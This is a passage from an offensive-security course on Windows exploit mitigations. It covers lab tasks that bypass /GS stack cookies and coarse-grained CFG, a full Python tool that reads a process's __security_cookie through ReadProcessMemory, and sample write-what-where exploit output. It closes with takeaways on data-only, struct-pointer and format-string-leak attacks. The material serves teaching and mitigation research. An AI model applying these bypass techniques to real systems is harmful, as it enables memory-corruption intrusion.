# offensive-windows-mitigations (continued - part 13)

   ```bash
   python exploits\sc_3_funcptr.py --exploit
   # All three builds: [DANGER] Executing: calc.exe
   # /GS doesn't help (struct members preserved)
   # CFG doesn't help (dangerous_handler is a valid function entry)
   ```

3. **Run the CFG coarse-grained test**:

   ```bash
   python exploits\sc_3_funcptr.py --cfg-test
   # TEST 1: Redirect to dangerous_handler (valid entry) -> CFG ALLOWS -> calc pops
   # TEST 2: Redirect to dangerous_handler+4 (mid-function)  -> CFG BLOCKS -> 0x80000003
   ```

4. **Analyze CFG validation in WinDbg**:

   ```bash
   # Launch CFG build under debugger

   # Break at the indirect call site (where handler is called)
   # First, find the call instruction in process_request:
   uf func_ptr_overwrite_cfg!process_request
   # Look for: call qword ptr [__guard_check_icall_fptr]
   #           call rax   (or similar indirect call pattern)

   # Set breakpoint at the CFG check:
   bp func_ptr_overwrite_cfg!process_request
   g
   # Feed the exploit payload from another terminal

   # Single-step through the CFG check:
   # The guard check validates RAX against the CFG bitmap.
   # If RAX = dangerous_handler (valid entry) -> check passes
   # If RAX = dangerous_handler+4 (mid-function) -> __fastfail

   # Watch the bitmap lookup:
   bp ntdll!LdrpValidateUserCallTarget
   g
   # When hit, examine:
   r rcx    # Target address being validated
   # Step through to see the bitmap check
   ```

5. **Verify CET independence**: All struct-based attacks succeed with CET enabled.
   CET protects `RET` instructions (backward edge), not indirect `CALL` (forward edge).
   The struct function pointer overwrite uses `CALL`, so CET is irrelevant.

#### Task 3: Cookie Analysis Tool

A functional tool that reads `__security_cookie` from a running process by
parsing the PE export directory and `.data` section. Requires the target
process to be compiled with debug symbols or the cookie offset found via
`dumpbin`.

```python
# cookie_analyzer.py
# Reads __security_cookie from a target Windows process.
#
# Usage:
#   python cookie_analyzer.py <pid> <cookie_rva>
#
# Find cookie_rva with:
#   dumpbin /symbols bin\realworld_server.exe | findstr __security_cookie
#   # Example: 00000000000A4560  __security_cookie
#   # RVA = 0xA4560
#
# Or in WinDbg:
#   x realworld_server!__security_cookie
#   # Subtract module base to get RVA

import ctypes
from ctypes import wintypes
import struct
import sys

kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
psapi = ctypes.WinDLL('psapi', use_last_error=True)

# Process access rights
PROCESS_VM_READ = 0x0010
PROCESS_QUERY_INFORMATION = 0x0400


def read_process_memory(handle, address, size):
    """Read 'size' bytes from 'address' in the target process."""
    buffer = ctypes.create_string_buffer(size)
    bytes_read = ctypes.c_size_t()
    ok = kernel32.ReadProcessMemory(
        handle,
        ctypes.c_void_p(address),
        buffer,
        size,
        ctypes.byref(bytes_read)
    )
    if not ok:
        err = ctypes.get_last_error()
        print(f"  [!] ReadProcessMemory failed at 0x{address:016X}: error {err}")
        return b""
    return buffer.raw[:bytes_read.value]


def get_module_base(handle):
    """
    Get the base address of the main module (the EXE) in the target process.
    Uses EnumProcessModulesEx — the first module is always the EXE itself.
    """
    hMods = (ctypes.c_void_p * 1024)()
    cbNeeded = wintypes.DWORD()
    ok = psapi.EnumProcessModulesEx(
        handle,
        ctypes.byref(hMods),
        ctypes.sizeof(hMods),
        ctypes.byref(cbNeeded),
        0x03  # LIST_MODULES_ALL
    )
    if not ok:
        print(f"  [!] EnumProcessModulesEx failed: {ctypes.get_last_error()}")
        return None

    # First module = main EXE
    base = hMods[0]
    if base is None or base == 0:
        return None

    # hMods[0] returns a Python int from c_void_p — use it directly for math,
    # but wrap in ctypes.c_void_p() when passing to API calls (large x64
    # addresses like 0x7FF6XXXXXXXX overflow if passed as plain int)
    mod_name = ctypes.create_string_buffer(260)
    psapi.GetModuleBaseNameA(handle, ctypes.c_void_p(base), mod_name, 260)

    print(f"  [*] Main module: {mod_name.value.decode()} @ 0x{base:016X}")
    return base


def analyze_cookie(pid, cookie_rva):
    """
    Read __security_cookie from a target process.

    The global __security_cookie is stored at a fixed RVA in the PE.
    It's initialized at process startup from entropy sources:
      - GetSystemTimeAsFileTime
      - GetCurrentProcessId / GetCurrentThreadId
      - QueryPerformanceCounter
      - Stack address

    On the stack, the cookie is XOR'd with RBP (x86) or RSP (x64)
    before being stored. The epilogue XORs again and compares with
    the global value. If they don't match -> __fastfail(2).
    """
    handle = kernel32.OpenProcess(
        PROCESS_VM_READ | PROCESS_QUERY_INFORMATION,
        False,
        pid
    )
    if not handle:
        print(f"[!] Failed to open PID {pid}: error {ctypes.get_last_error()}")
        print("    Ensure you have debug privileges (run as Administrator).")
        return

    print(f"[*] Opened PID {pid}")

    # Step 1: Find main module base address
    base = get_module_base(handle)
    if base is None:
        print("[!] Could not determine module base")
        kernel32.CloseHandle(handle)
        return

    # Step 2: Read __security_cookie at base + RVA
    cookie_addr = base + cookie_rva
    print(f"  [*] __security_cookie @ 0x{cookie_addr:016X} (base + 0x{cookie_rva:X})")

    data = read_process_memory(handle, cookie_addr, 8)
    if len(data) < 8:
        print("[!] Failed to read cookie value")
        kernel32.CloseHandle(handle)
        return

    cookie = struct.unpack('<Q', data)[0]
    print(f"  [+] __security_cookie = 0x{cookie:016X}")

    # Step 3: Analyze cookie properties
    print(f"\n[*] Cookie Analysis:")
    print(f"  Entropy bits: {bin(cookie).count('1')} of 64 set")

    # Check for weak/default cookies (should never appear in release)
    WEAK_COOKIES = [
        0x00002B992DDFA232,  # Default x64 cookie (uninitialized)
        0x0000BB40E64E6917,  # Another known default
        0x00000000BB40E64E,  # 32-bit default
    ]
    if cookie in WEAK_COOKIES:
        print(f"  [!] WARNING: Default/weak cookie detected!")
        print(f"      This means __security_init_cookie() may not have run.")
    else:
        print(f"  [*] Cookie appears properly randomized")

    # Check high 16 bits (should be non-zero for good entropy)
    if (cookie >> 48) == 0:
        print(f"  [!] WARNING: Upper 16 bits are zero — reduced entropy")
        print(f"      Expected full 64-bit entropy on x64 Windows 8+")
    else:
        print(f"  [*] Full 64-bit entropy present")

    # Step 4: Read .data section to find other interesting values nearby
    # The cookie is typically near the start of .data
    print(f"\n[*] Memory around cookie (±32 bytes):")
    context_data = read_process_memory(handle, cookie_addr - 32, 72)
    if context_data:
        for i in range(0, len(context_data), 8):
            offset = i - 32
            val = struct.unpack('<Q', context_data[i:i+8])[0]
            marker = " <-- __security_cookie" if offset == 0 else ""
            print(f"  [{offset:+4d}] 0x{val:016X}{marker}")

    kernel32.CloseHandle(handle)
    print(f"\n[*] Done. To see the stack-stored (XOR'd) cookie:")
    print(f"    Attach WinDbg -> bp on a /GS function -> examine [rsp+N]")
    print(f"    Stack cookie = global cookie XOR RSP (x64)")


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python cookie_analyzer.py <pid> <cookie_rva_hex>")
        print("")
        print("Find cookie RVA:")
        print("  dumpbin /symbols bin\\target.exe | findstr __security_cookie")
        print("  # Take the hex address (e.g., 00000000000A4560 -> 0xA4560)")
        print("")
        print("Example:")
        print("  # Start target in one terminal:")
        print("  bin\\realworld_server.exe")
        print("  # Find PID:  tasklist | findstr realworld")
        print("  # Find RVA:  dumpbin /symbols bin\\realworld_server.exe | findstr __security_cookie")
        print("  python cookie_analyzer.py 1234 0xA4560")
        sys.exit(1)

    pid = int(sys.argv[1])
    cookie_rva = int(sys.argv[2], 16)
    analyze_cookie(pid, cookie_rva)
```

**Expected Output**:

```bash
c:\Windows_Mitigations_Lab> python cookie_analyzer.py 9968 0xA4560
#[*] Opened PID 9968
#  [*] Main module: realworld_server.exe @ 0x00007FF679980000
#  [*] __security_cookie @ 0x00007FF679A24560 (base + 0xA4560)
#  [+] __security_cookie = 0x00004336AA6DF55D
#
#[*] Cookie Analysis:
#  Entropy bits: 25 of 64 set
#  [*] Cookie appears properly randomized
#  [*] Full 64-bit entropy present
#
#[*] Memory around cookie (±32 bytes):
#  [ -32] 0x0000000000000000
#  [ -24] 0x0000000000000000
#  [ -16] 0x0000000000000001
#  [  -8] 0x00007FF679981000
#  [  +0] 0x00004336AA6DF55D <-- __security_cookie
#  [  +8] 0x0000000000000000
#  [ +16] 0x0000000000000000
#  [ +24] 0x0000000000000000
#  [ +32] 0x0000000000000000
#
#[*] Done. To see the stack-stored (XOR'd) cookie:
#    Attach WinDbg -> bp on a /GS function -> examine [rsp+N]
#    Stack cookie = global cookie XOR RSP (x64)
```

#### Task 4: Write-What-Where Lab — Global Function Pointer Attack

Demonstrate that `/GS` cookies are completely irrelevant when the vulnerability
is a Write-What-Where primitive (no stack corruption needed).

1. **Compile the www_vuln.c** (with `/GS` enabled — it won't help):

   ```bash
   cd C:\Windows_Mitigations_Lab
   cl /GS /Zi /D_CRT_SECURE_NO_WARNINGS src\www_vuln.c ^
      /Fe:bin\www_vuln.exe /link /NXCOMPAT /DYNAMICBASE:NO /FIXED /DEBUG
   ```

2. **Run the exploit** (addresses auto-parsed, no manual updates needed):

   ```bash
   python exploits\sc_www.py
   # Expected:
   #   [+] dangerous_action  = 0x0000000140001E33
   #   [+] cleanup_handler   @ 0x00000001400A4568 (address of global variable)
   #   [*] Payload (48 bytes):
   #   [*]   [36..39]  value: 0x40001E33 (low dword of dangerous_action)
   #   [*]   [40..47]  target: 0x00000001400A4568 (&cleanup_handler)
   #   [!] PWNED! Running dangerous action!
   #   [+] Clean exit (0x0) — cookie was never corrupted
   ```

3. **Verify cookie was untouched** — the exit code is `0x0` (clean), not `0xc0000409`.
   The `fread` reads exactly `sizeof(WriteRequest)` = 48 bytes into the struct.
   No bytes overflow past the struct into the stack cookie.

4. **Compare with stack-based attacks**: In Techniques 1-3, we corrupted function
   pointers that were struct members on the **stack**. Here, we use struct fields
   as **parameters** to an arbitrary write that targets a **global** function pointer.
   The stack cookie is simply never involved.

5. **Key insight**: `/GS` only detects corruption of the stack frame between the
   buffer and the return address. Writes to globals, heap, or other non-stack
   targets bypass `/GS` entirely. This is why defense-in-depth matters.

### Key Takeaways

1. **Stack cookies are bypassable through multiple vectors**: Information leaks (format string -> cookie recovery), struct-based function pointer overwrites (C standard §6.7.2.1 guarantees member order, `/GS` does NOT reorder struct internals), exception-based bypasses (cookie checked at `ret`, not at exception), and Write-What-Where primitives (target globals, never touch the cookie)
2. **`/GS` variable reordering has a critical blind spot**: While `/GS` moves arrays to higher stack addresses (next to the cookie), it cannot reorder **struct members** — the C standard requires preserved declaration order. Placing a buffer and function pointer in the same struct creates an exploitable layout that `/GS` cannot fix
3. **CET shadow stacks completely block return address hijacking**: Not "makes it harder" — **impossible**. The shadow stack is a hardware-protected copy of return addresses. Every `RET` compares both copies; mismatch -> `#CP` exception -> kernel kills the process via `__fastfail` -> exit code `0x80000003` (STATUS_BREAKPOINT). No user-mode recovery. This is why data-only and indirect `CALL` attacks are the modern approach
4. **CFG is coarse-grained — proven empirically**: MSVC CFG (`/guard:cf`) checks "is the target ANY valid function entry point?" — NOT "should THIS call site call THAT function." We proved this: redirecting `safe_handler` -> `dangerous_handler` passes CFG because `dangerous_handler` is a valid function. Only `dangerous_handler+4` (mid-function) is blocked with `0x80000003`. Fine-grained CFI (Clang `-fsanitize=cfi`) validates type signatures and would block this
5. **Data-only attacks bypass /GS + CET + coarse-grained CFG simultaneously**: Corrupting a security flag (`is_admin` in Technique 4), a function pointer in a struct (Techniques 1-3), or a global function pointer via Write-What-Where (Scenario 2) — none of these trigger any of the three mitigations
6. **Exception-based timing window**: `/GS` cookies are validated at function **return** (`__security_check_cookie` in the epilogue). If an exception fires between the overflow and the return, the `__except` handler reads already-corrupted data before the cookie is ever checked. On x64, this is NOT an SEH chain overwrite (impossible — table-based `.pdata`), but a data-corruption-before-check attack
7. **MSVCRT format strings differ from glibc in exploit-critical ways**:
   - `%p` prints bare hex (`000000000014FA48`) — no `0x` prefix
   - Positional `%N$x` is NOT supported — must use sequential `%p` and count offsets
   - `printf("%s", NULL)` prints `(null)` instead of crashing — cannot trigger exceptions this way
   - `_vsnprintf` buffer size limits how many values you can leak (512 bytes / 17 chars per `%p.` ≈ 30 values)
8. **ASLR interacts with all techniques**: With ASLR enabled (`/DYNAMICBASE`), leaked code pointers are 64KB-aligned-randomized. Partial overwrites (Technique 2) become harder because upper address bytes are randomized. Format string leaks are the primary ASLR defeat mechanism (leak -> calculate base -> build payload)
9. **Defense in depth is essential — no single mitigation is sufficient**:
   - `/GS` alone: bypassed by structs, exceptions, WWW, info leaks
   - CFG alone: bypassed by valid function redirects, data-only attacks
   - CET alone: bypassed by indirect CALL attacks, data-only attacks
   - ASLR alone: bypassed by info leaks (format strings, side channels)
   - All together: significantly raises the bar, but data-only attacks targeting application logic (not control flow) remain viable

### Discussion Questions

1. **Can you overflow past the stack cookie without corrupting it?**
   Yes — three proven methods from this lab:
   (a) Struct members: overflow within a struct corrupts the function pointer at a known offset but never reaches the cookie (Techniques 1-3).
   (b) Write-What-Where: use overflow to control struct fields that parameterize an arbitrary write to a global pointer (Scenario 2).
   (c) Exception window: corrupt data before the cookie is checked — the `__except` handler reads corrupted values mid-function (Technique 4).

2. **What happens if you leak the stack cookie value? Can CET still protect you?**
   Leaking the cookie lets you place the correct value in your overflow payload, surviving the `/GS` epilogue check. However, on CET-enabled systems, the return address is also validated against the shadow stack — the attacker cannot modify the shadow stack from user mode. So even with a leaked cookie, ROP/return address overwrites are blocked. The attacker must use data-only techniques (struct function pointers, global pointers, security flags) that don't involve `RET` hijacking.

3. **Why does CFG allow redirecting `safe_handler` -> `dangerous_handler`? What would block it?**
   CFG maintains a bitmap of valid function entry points. `dangerous_handler` IS a valid function entry, so CFG allows the call. CFG doesn't check "should this specific call site call this specific function" — it only checks "is the target a function entry at all." This is coarse-grained CFI. Fine-grained CFI (e.g., Clang's `-fsanitize=cfi`) would block this by verifying the function pointer's type signature matches the call site's expected signature. MSVC's XFG (eXtended Flow Guard) also adds type-based hashing but is not yet widely deployed.

4. **Why is SafeSEH only for 32-bit applications?**
   On x86, the SEH chain is stored on the stack — the attacker can overwrite exception handler pointers via buffer overflow. SafeSEH validates handlers against a table of known-good handlers. On x64, Windows uses table-based exception handling: `RUNTIME_FUNCTION` entries in the read-only `.pdata` PE section map instruction ranges to unwind info. The SEH chain doesn't exist on the stack, so there's nothing to overwrite. SafeSEH is unnecessary on x64 because the attack vector it protects against doesn't exist.

5. **If CET blocks return address overwrites, what attack classes remain viable?**
   Proven in this lab:
   - Struct-based function pointer corruption (indirect `CALL`, not `RET`) — Techniques 1-3
   - Data-only attacks (corrupt `is_admin`, config flags, file paths) — Technique 4
   - Write-What-Where to global function pointers — Scenario 2
   - JOP (Jump-Oriented Programming) — uses `JMP`, not `RET`
   - COP (Call-Oriented Programming) — uses `CALL`, not `RET`
   - Heap-based attacks (vtable overwrites via heap corruption) — not covered in depth here but CFG coarse-grained limitation applies

## Day 3: Control Flow Integrity (CFG, CET, XFG)

- **Goal**: Understand modern control-flow protection mechanisms.
- **Activities**:
  - _Reading_:
    - [Control Flow Guard](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard)
    - [Intel CET Documentation](https://www.intel.com/content/www/us/en/developer/articles/technical/technical-look-control-flow-enforcement-technology.html)
  - _Online Resources_:
    - [CFG Internals](https://blackhat.com/docs/us-15/materials/us-15-Zhang-Bypass-Control-Flow-Guard-Comprehensively-wp.pdf)
    - [CET Deep Dive](https://cdrdv2-public.intel.com/784473/784473_Intel%20Platform%20Security.pdf)
  - _Tool Setup_:
    - Windows 11 24H2 (for CET support)
    - Visual Studio 2022
    - WinDbg Preview
  - _Exercise_:
    - Enable CFG and test indirect call protection
    - Verify CET shadow stack
    - Observe XFG strict enforcement

### Control Flow Guard (CFG)

**What is CFG?**:

- Validates indirect call/jump targets
- Prevents control-flow hijacking
- Introduced in Windows 8.1/10
- Compiler + OS enforcement

**How CFG Works**:

```c
// Without CFG:
void (*func_ptr)() = user_controlled_value;
func_ptr();  // Jumps anywhere!

// With CFG:
void (*func_ptr)() = user_controlled_value;
// Compiler inserts:
if (!__guard_check_icall_fptr(func_ptr)) {
    __guard_icall_failure(func_ptr);  // Terminates
}
func_ptr();  // Only if valid target
```

### CFG Protection Scope: What It Blocks vs. What It Doesn't

> [!IMPORTANT]
> **CFG is forward-edge CFI only.** It validates indirect calls and jumps, but does NOT
> protect return addresses (backward-edge). ROP attacks using `ret` instructions are
> NOT blocked by CFG—that's what CET Shadow Stack is for.

**CFG Protection Matrix**:

| Attack Type                         | CFG Blocks? | Why / Why Not                                       |
| ----------------------------------- | ----------- | --------------------------------------------------- |
| **Indirect call to shellcode**      | Yes         | Shellcode address not in valid target bitmap        |
| **Indirect call to non-CFG DLL**    | Yes         | Non-CFG module functions not marked valid           |
| **vtable pointer overwrite**        | Yes\*       | \*Only if call site is CFG-instrumented             |
| **Function pointer overwrite**      | Yes\*       | \*Only if the call site uses `__guard_check_icall`  |
| **ROP chain (using `ret`)**         | No          | CFG doesn't validate return addresses               |
| **Direct call to attacker code**    | No          | Direct calls (`call 0x1234`) not validated          |
| **JOP (jump-oriented programming)** | Partial     | CFG validates `jmp [reg]` but not all gadget chains |
| **Data-only attacks**               | No          | CFG only protects control flow, not data            |
| **Calling valid but dangerous API** | No          | `VirtualProtect` is a valid CFG target              |
| **Type confusion (same signature)** | No          | CFG doesn't check function types (XFG does)         |

**Key Limitations to Understand**:
